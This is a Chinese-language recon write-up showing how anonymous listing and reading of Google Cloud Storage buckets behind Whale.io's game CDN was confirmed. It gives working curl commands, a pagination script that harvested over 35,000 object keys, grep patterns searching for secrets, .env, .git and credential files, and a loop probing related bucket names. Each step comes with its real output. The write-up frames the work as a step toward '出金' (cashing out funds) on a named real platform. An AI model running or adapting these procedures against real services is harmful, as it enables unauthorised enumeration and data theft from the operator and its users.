# GCS 桶匿名 ListBucket + 匿名 GetObject（Whale.io cdn-games 系列）

## 前置条件
- 无需任何凭据、账号、Cookie、API key。
- 公网可达 `cdn-games.<brand>` 或 `storage.googleapis.com`。
- 执行机若有系统代理，所有 curl 必须加 `--noproxy '*'`，否则回显来自代理/边缘，无法归因。

## 步骤 1：CDN 域根路径定性
```bash
curl -s --noproxy '*' -D hdr.txt 'https://cdn-games.whale.io/' -o cdngames_list.xml
head -20 hdr.txt
```
成立判据（本案原始回显）：
```
HTTP/2 200
content-type: application/xml; charset=UTF-8
server: UploadServer
x-goog-metageneration: 5

<?xml version='1.0' encoding='UTF-8'?>
<ListBucketResult ...>
  <Name>cdn-games-eu-production</Name>
  <IsTruncated>true</IsTruncated>
  <Contents><Key>/evolution/evo_lightningbacbo.jpg</Key>...
```
要点：`server: UploadServer` 与 `x-goog-metageneration` 是 GCS 特征；`<Name>` 给出真实桶名，后续可绕开 CDN 直连。

## 步骤 2：直连 storage.googleapis.com 复核（证明是桶 IAM 而非 CDN 配置）
```bash
curl -s --noproxy '*' 'https://storage.googleapis.com/cdn-games-eu-production/?max-keys=5' -o gcs_direct.xml
grep -c '<Key>' gcs_direct.xml
```
200 + ListBucketResult → 桶的 `allUsers` 具备 `storage.objects.list`。

## 步骤 3：全量分页枚举（本次 36 页 / 35,235 键）
`gcs_bucket_list.sh`：
```bash
#!/bin/bash
# paginate GCS bucket listing via S3-compatible XML API on cdn-games.<brand>
UA="$ARTEX_UA"
base="https://cdn-games.whale.io/"
marker=""
: > work/all_keys.txt
for i in $(seq 1 40); do
  url="${base}?max-keys=1000"
  if [ -n "$marker" ]; then url="${url}&marker=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$marker")"; fi
  out="work/page_$i.xml"
  code=$(curl -s --noproxy '*' -m 60 -A "$UA" -o "$out" -w "%{http_code}" "$url")
  n=$(grep -o '<Key>' "$out" | wc -l | tr -d ' ')
  echo "page=$i code=$code keys=$n"
  python3 - "$out" >> work/all_keys.txt <<'PY'
import sys,re
d=open(sys.argv[1],encoding='utf-8',errors='replace').read()
for m in re.finditer(r'<Contents>.*?<Key>(.*?)</Key>.*?</Contents>',d,re.S):
    print(m.group(1))
PY
  marker=$(python3 -c "
import re,sys
d=open('$out',encoding='utf-8',errors='replace').read()
m=re.search(r'<NextMarker>(.*?)</NextMarker>',d,re.S)
print(m.group(1) if m else '')
")
  if [ -z "$marker" ] || [ "$n" -eq 0 ]; then break; fi
done
wc -l work/all_keys.txt
```
实测输出节选：
```
page=1 code=200 keys=1000
...
page=36 code=200 keys=235
35235 work/all_keys.txt
```
键样例（均为素材/字体/JSON 索引）：
```
/evolution/evo_lightningbacbo.jpg
/evoplay/evp_wildpounce.jpg
/hacksawgaming/hsg_hootshotthesheriff.jpg
/just%20slots/js_bookofarcane.jpg
```
注意键以 `/` 开头、部分含 `%20`，拼 URL 时直接 `${base}${key#/}`。

## 步骤 4：敏感面判定（本案结论：无敏感物）
```bash
grep -icE '(config|secret|backup|\.git|\.env|credential|token|key)' work/all_keys.txt   # 122
grep -iE '(config|secret|backup|\.git|\.env|credential|token|sql|dump|zip)' work/all_keys.txt | head
```
122 条命中经人工核对均为 `*_keyart.jpg` 一类素材名，无配置/源码/连接串/凭据 → 不得据此声称资金面。

## 步骤 5：同族桶横向探测
```bash
for b in cdn-games-eu-production whale-marketing whale-lootbox-images whale-media; do
  code=$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' "https://storage.googleapis.com/$b/?max-keys=5")
  echo "$b $code"
done
```
实测：`cdn-games-eu-production 200`、`whale-marketing 200（436 键）`、`whale-lootbox-images 200（1000 键）`、`whale-media 403 AccessDenied`。

## 步骤 6：匿名读对象
```bash
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{content_type} %{size_download}\n' \
  'https://cdn-games.whale.io/evolution/evo_lightningbacbo.jpg'
# 200 image/jpeg 79200
```

## 判据汇总
| 观察 | 结论 |
|---|---|
| CDN 根 200 + `<ListBucketResult>` | 匿名 list 开放 |
| storage.googleapis.com 同桶 200 | 桶 IAM allUsers 授权，非 CDN 误配 |
| `<NextMarker>` 持续非空 | 可翻页至全量 |
| 对象 GET 200 + 正确 content-type | 匿名 get 同时开放 |
| 403 AccessDenied | 桶存在但关闭匿名 |
| 404 NoSuchBucket | 桶名不存在 |

## 未做/边界
- 未验证匿名写（`storage.objects.create`）：本次受"只读"约束，写测试需单独授权。
- 本次内容不含源码、配置、连接串、凭据，故对"打到出金"无直接贡献，仅形成资产清单与桶命名情报。
